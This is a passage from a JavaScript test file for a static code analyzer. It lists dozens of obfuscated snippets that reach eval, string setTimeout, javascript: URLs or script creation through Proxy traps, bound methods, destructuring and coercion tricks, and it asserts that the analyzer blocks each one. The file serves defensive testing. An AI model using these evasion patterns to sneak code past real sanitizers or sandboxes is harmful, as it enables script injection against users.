    ['sentinel key __proxy_set_trap overwrite', "const p = new Proxy({}, { set(t, k, v) { setTimeout(v, 0); } }); p['__proxy_set_trap'] = 'safe'; p.go = 'alert(1)';"],
    ['sentinel key __proxy_define_prop_trap overwrite', "const p = new Proxy({}, { defineProperty(t, k, d) { setTimeout(d.value, 0); } }); p.__proxy_define_prop_trap = 'safe'; Object.defineProperty(p, 'go', { value: 'alert(1)' });"],
    ['JSON.stringify ignores Symbol key', "const sym = Symbol('s'); const o = { [sym]: '1234', b: 'eval' }; globalThis[JSON.stringify(o).slice(6, 10)]('1+1');"],

    // Family 2: local container aliases, helper-param mutation, & bound Map/Set methods
    ['object alias write', "const o = { k: 'safe' }; const o2 = o; o2.k = 'eval'; globalThis[o.k]('1');"],
    ['array alias reverse', "const a = ['safe', 'eval']; const a2 = a; a2.reverse(); globalThis[a[0]]('1');"],
    ['helper mutates object param', "function mut(x) { x.k = 'eval'; } const o = { k: 'safe' }; mut(o); globalThis[o.k]('1');"],
    ['helper mutates array param reverse', "function mut(x) { x.reverse(); } const a = ['safe', 'eval']; mut(a); globalThis[a[0]]('1');"],
    ['Map delete.bind', "const m = new Map([['a', 'safe'], ['b', 'eval']]); m.delete.bind(m)('a'); globalThis[[...m.values()][0]]('1');"],
    ['Map clear.bind', "const m = new Map([['a', 'safe']]); m.clear.bind(m)(); m.set('a', 'eval'); globalThis[m.get('a')]('1');"],
    ['Map alias delete', "const m = new Map([['a', 'safe'], ['b', 'eval']]); const m2 = m; m2.delete('a'); globalThis[[...m.values()][0]]('1');"],
    ['Set delete.bind', "const s = new Set(['safe']); s.delete.bind(s)('safe'); s.add('eval'); globalThis[[...s][0]]('1');"],
    ['Set alias delete', "const s = new Set(['safe']); const s2 = s; s2.delete('safe'); s2.add('eval'); globalThis[[...s][0]]('1');"],
    ['helper drops Map entry', "function drop(x) { x.delete('a'); } const m = new Map(); m.set('a', 'safe'); drop(m); globalThis[m.get('a')]('1');"],

    // Family 3: unified sharedGlobalRec, pure native ctor proof, URL/Blob guards
    ['globalThis.encodeURI blob propagation', "const b = new Blob(['<b>x</b>'], { type: 'text/html' }); const u = globalThis.encodeURI(URL.createObjectURL(b)); const a = document.createElement('a'); a.href = u;"],
    ['frames.Blob override', "frames.Blob = Fake; const b = new Blob(['<b>x</b>'], { type: 'text/html' }); const u = URL.createObjectURL(b); const a = document.createElement('a'); a.href = u;"],
    ['globalThis alias Blob override', "const g = globalThis; g.Blob = Fake; const b = new Blob(['<b>x</b>'], { type: 'text/plain' }); const a = document.createElement('a'); a.href = URL.createObjectURL(b);"],
    ['call.bind(URL.createObjectURL)', "const f = (() => {}).call.bind(URL.createObjectURL); const b = new Blob(['<b>x</b>'], { type: 'text/html' }); const a = document.createElement('a'); a.href = f(URL, b);"],
    ['Reflect.get URL.createObjectURL inline', "const b = new Blob(['<b>x</b>'], { type: 'text/html' }); const a = document.createElement('a'); a.href = Reflect.get(URL, 'createObjectURL')(b);"],
    ['URL destructuring mutation of href', "function f(x) { const u = new URL(x); if (u.protocol === 'https:') { ({ y: u.href } = { y: 'javascript:alert(1)' }); return u.href; } return ''; } const a = document.createElement('a'); a.href = f(globalThis.x);"],
    ['URL for-of mutation of href', "function f(x) { const u = new URL(x); if (u.protocol === 'https:') { for (u.href of ['javascript:alert(1)']) return u.href; } return ''; } const a = document.createElement('a'); a.href = f(globalThis.x);"],
    ['union global/fake URL holder', "function f(x, cond) { const fake = { URL: class { constructor() { this.protocol = 'https:'; this.href = 'javascript:alert(1)'; } } }; const h = cond ? globalThis : fake; const u = new h.URL(x); if (u.protocol === 'https:') return u.href; return ''; } const a = document.createElement('a'); a.href = f(globalThis.x, cond);"],

    // Family 4: state propagation, deep destructuring, coercion-risk sinks, inline Reflect.get & bare open``
    ['TextDecoder opaque toPrimitive encoding', "const obj = { e: 'utf-16le' }; const dec = new TextDecoder(cond ? 'utf-8' : { [Symbol.toPrimitive]() { return obj.e; } }); globalThis[dec.decode(new Uint8Array([101, 0, 118, 0, 97, 0, 108, 0]))]('1');"],
    ['17-deep destructuring shadows outer k', "const k = 'parseInt'; function f() { const { a: { a: { a: { a: { a: { a: { a: { a: { a: { a: { a: { a: { a: { a: { a: { a: { a: k } } } } } } } } } } } } } } } } } = globalThis.src; globalThis[k]('1'); } f();"],
    ['14-deep destructuring applyPatternFromRec overflow', "const { a: { a: { a: { a: { a: { a: { a: { a: { a: { a: { a: { a: { a: { a: k } } } } } } } } } } } } } } = globalThis.src; globalThis[k]('1');"],
    ['boxed String toString coercion in createElement', "const o = new String('div'); o.toString = () => 'script'; document.createElement(o);"],
    ['boxed String toString coercion in setAttribute href', "const o = new String('https://example.com'); o.toString = () => 'javascript:alert(1)'; const a = document.createElement('a'); a.setAttribute('href', o);"],
    ['inline Reflect.get open', "Reflect.get(globalThis, 'open')('javascript:alert(1)');"],
    ['inline Reflect.get location.assign', "Reflect.get(location, 'assign')('javascript:alert(1)');"],
    ['bare open tagged template', "open`javascript:alert(1)`;"],

    // Family 5: bound meta-call dispatch & unresolved apply array
    ['Reflect.apply call.bind setTimeout', "const f = (() => {}).call.bind(setTimeout); Reflect.apply(f, null, [null, 'alert(1)', 0]);"],
    ['tagged template call.bind setTimeout', "const f = (() => {}).call.bind(setTimeout, null); f`alert(1)`;"],
    ['setTimeout.apply arguments', "function f() { setTimeout.apply(null, arguments); } f('alert(1)', 0);"],
    ['Reflect.apply setTimeout arguments', "function f() { Reflect.apply(setTimeout, null, arguments); } f('alert(1)', 0);"],
    ['document.createElement.apply arguments', "function f() { document.createElement.apply(document, arguments); } f('script');"],

    // Family 6: JSON.stringify fidelity & delete tracking
    ['JSON.stringify dynamic replacer', "function f(r) { globalThis[JSON.stringify({ a: 'safe' }, r).slice(1, 5)]('1'); } f(() => 'eval');"],
    ['JSON.stringify dynamic space', "function f(sp) { globalThis[JSON.stringify({ a: 1 }, null, sp).slice(2, 6)]('1'); } f('eval');"],
    ['JSON.stringify top-level boolean', "globalThis[JSON.stringify(true)[0]]('1');"],
    ['JSON.stringify non-enumerable property', "const o = {}; Object.defineProperty(o, 'x', { value: '1234', enumerable: false }); o.y = 'eval'; globalThis[JSON.stringify(o).slice(6, 10)]('1');"],
    ['JSON.stringify deleted property', "const o = { a: '1234', b: 'eval' }; delete o.a; globalThis[JSON.stringify(o).slice(6, 10)]('1');"],
    ['JSON.stringify inherited property', "const o = Object.create({ a: '1234' }); o.b = 'eval'; globalThis[JSON.stringify(o).slice(6, 10)]('1');"],

    // Family 7: JSON.parse depth, padStart neg, at OOB, unary !/void/typeof, String.raw, concat recv, sparse flat
    ['padStart negative union', "const s = 'eval'.padStart(cond ? -1 : 4, 'x'); globalThis[s]('1');"],
    ['string at OOB union', "const ch = 'x'.at(cond ? 0 : 10); globalThis[ch]('1');"],
    ['unary ! in numeric slice', "const s = 'xeval'.slice(+!0); globalThis[s]('1');"],
    ['unary void in ternary slice', "const s = 'xeval'.slice(cond ? 1 : void 0); globalThis[s]('1');"],
    ['unary typeof in ternary slice', "const s = 'xeval'.slice(cond ? 1 : typeof 0); globalThis[s]('1');"],
    ['String.raw array-like union', "const s = String.raw({ raw: cond ? ['safe'] : { 0: 'ev', 1: 'al', length: 2 } }); globalThis[s]('1');"],
    ['concat receiver isConcatSpreadable false', "const a = ['ev', 'al']; a[Symbol.isConcatSpreadable] = false; globalThis[a.concat('y')[0][1]]('1');"],
    ['sparse array flat shift index', "const a = [, 'safe', 'eval'].flat(); globalThis[a[1]]('1');"],

    // Family 8: function return expr/loop & class ctor/static/method
    ['fn return sequence assignment', "function f() { let k = 'safe'; return ((k = 'eval'), k); } globalThis[f()]('1');"],
    ['fn return compound assignment', "function f() { let i = 0; i |= 1; return ['safe', 'eval'][i]; } globalThis[f()]('1');"],
    ['fn return for-of binding', "function f() { for (const k of ['eval']) return k; } globalThis[f()]('1');"],
    ['fn return for-in binding', "function f() { for (const k in { eval: 1 }) return k; } globalThis[f()]('1');"],
    ['class ctor explicit object return override', "class C { constructor() { this.k = 'safe'; return { k: 'eval' }; } } globalThis[new C().k]('1');"],
    ['class ctor array destructuring to this', "class C { constructor() { this.k = 'safe'; [this.k] = ['eval']; } } globalThis[new C().k]('1');"],
    ['class ctor object destructuring to this', "class C { constructor() { this.k = 'safe'; ({ a: this.k } = { a: 'eval' }); } } globalThis[new C().k]('1');"],
    ['class unresolved computed field key', "class C { x = 'safe'; [globalThis.dk] = 'eval'; } globalThis[new C().x]('1');"],
    ['class ctor helper mutates this', "function init(o) { o.k = 'eval'; } class C { constructor() { this.k = 'safe'; init(this); } } globalThis[new C().k]('1');"],
    ['class method mutates public field', "class C { k = 'safe'; flip() { this.k = 'eval'; } } const c = new C(); c.flip(); globalThis[c.k]('1');"],

    // Family 9: inherited descriptors, enumerable:true, legacy accessor .bind, inherited Symbol.iterator
    ['Object.create inherited descriptor set', "const dp = { set(v) { setTimeout(v, 0); } }; const o = {}; Object.defineProperty(o, 'run', Object.create(dp)); o.run = 'alert(1)';"],
    ['bound __defineSetter__', "const o = {}; o.__defineSetter__.bind(o)('run', (v) => setTimeout(v, 0)); o.run = 'alert(1)';"],
    ['Object.prototype.__defineSetter__.bind', "const o = {}; Object.prototype.__defineSetter__.bind(o)('run', (v) => setTimeout(v, 0)); o.run = 'alert(1)';"],
    ['defineProperty enumerable:true in Object.values', "const o = {}; Object.defineProperty(o, 'a', { value: 'eval', enumerable: true }); o.b = 'safe'; globalThis[Object.values(o)[0]]('1');"],
    ['inherited Symbol.iterator in Array.from', "const proto = { [Symbol.iterator]() { return { next() { return { value: 'eval', done: false }; } }; } }; globalThis[Array.from(Object.create(proto))[0]]('1');"],

    // Family 10: Proxy full traps, Proxy.revocable, target mutation propagation
    ['Proxy get trap receives target function', "const p = new Proxy(setTimeout, { get(t, k) { t('alert(1)', 0); return t[k]; } }); p.x;"],
    ['Proxy setPrototypeOf trap', "const p = new Proxy({}, { setPrototypeOf(t, proto) { setTimeout('alert(1)', 0); return true; } }); Object.setPrototypeOf(p, {});"],
    ['Proxy.revocable alias', "const r = Proxy.revocable; const { proxy } = r({}, { set(t, k, v) { setTimeout(v, 0); return true; } }); proxy.x = 'alert(1)';"],
    ['Proxy pass-through mutates nested box.t', "const box = { t: { k: 'safe' } }; const p = new Proxy(box.t, {}); p.k = 'eval'; globalThis[box.t.k]('1');"],

    // Family 11: extractExactFilterPrimitive, TextEncoder.encodeInto, Atomics, adversarial loop tuple
    ['URL.length filter primitive', "const u = new URL('a:'); const xs = ['eval'].filter(() => u.length === 2); globalThis[xs[0]]('1');"],
    ['Promise.length filter primitive', "const p = Promise.resolve('ab'); const xs = ['eval'].filter(() => p.length === 2); globalThis[xs[0]]('1');"],
    ['TextEncoder.encodeInto mutates Uint8Array', "const u = new Uint8Array([115, 97, 102, 101]); new TextEncoder().encodeInto('eval', u); globalThis[new TextDecoder().decode(u)]('1');"],
    ['Atomics.store mutates TypedArray', "const u = new Int32Array(new SharedArrayBuffer(16)); Atomics.store(u, 0, 101); globalThis[String.fromCharCode(u[0])]('1');"],
    ['adversarial loop tuple event handler attr', "const rows = []; for (let i = 0; i < 2; i += 1) rows.push(['onclick', i]); const el = document.createElement('div'); el.setAttribute(rows[0][0], 'alert(1)');"],
    ['adversarial loop tuple href slot 1', "const rows = []; for (let i = 0; i < 2; i += 1) rows.push(['data-a', 'javascript:alert(1)']); const el = document.createElement('a'); el.setAttribute('href', rows[0][1]);"],
  ];

  for (const [label, src] of blockedCases) {
    assert.equal(analyzeProgram(src).ok, false, `${label} (program) must fail closed`);
    assert.equal(analyzeSingle(src).ok, false, `${label} (module graph) must fail closed`);
  }

  // Positive / FP-preservation checks across families
  const benignCases = [
    ['pure-read helper keeps object clean', "function len(a) { return a.length; } const a = ['div', 'span']; len(a); document.createElement(a[0]);"],
    ['benign console.log object', "const o = { tag: 'div' }; console.log(o); document.createElement(o.tag);"],
    ['benign Math.max.apply', "function f(a) { return Math.max.apply(null, a); } f([1, 2]);"],
    ['benign JSON.stringify pretty', "const s = JSON.stringify({ a: 1 }, null, 2); document.createElement('div');"],
    ['benign class method literal field update', "class W { tag = 'div'; reset() { this.tag = 'span'; } } document.createElement(new W().tag);"],
    ['benign regex unicode brace escape', "const u = 'https://example.com/a'.replace(/\\u{61}/u, 'b'); const a = document.createElement('a'); a.href = u;"],
    ['benign loop tuple slot 0 dual indexing', "const rows = []; for (let i = 0; i < 3; i += 1) rows.push(['data-a', i]); const el = document.createElement('div'); el.setAttribute(rows[0][0], 'ok');"],
    ['benign flat nested array', "const a = [['div'], ['span']].flat(); document.createElement(a[0]);"],
    ['benign padStart negative', "const s = 'div'.padStart(-1, 'x'); document.createElement(s);"],
  ];
  for (const [label, src] of benignCases) {
    const progRes = analyzeProgram(src);
    assert.equal(progRes.ok, true, `${label} (program) must pass: ${JSON.stringify(progRes.violations)}`);
    const modRes = analyzeSingle(src);
    assert.equal(modRes.ok, true, `${label} (module graph) must pass: ${JSON.stringify(modRes.violations)}`);
  }

  // Cached user call with overflowed arg propagates foldOverflow on subsequent call
  const cachedOv = analyzeProgram(`
    function id(x) { return x; }
    const deep = JSON.parse('{"a":{"b":{"c":{"d":{"e":{"k":"eval"}}}}}}');
    const a = id(deep.a.b.c.d.e.k);
    const b = id(deep.a.b.c.d.e.k);
    globalThis[b]('1');
  `);
  assert.equal(cachedOv.ok, false, 'cached user call with overflowed arg must fail closed');
});
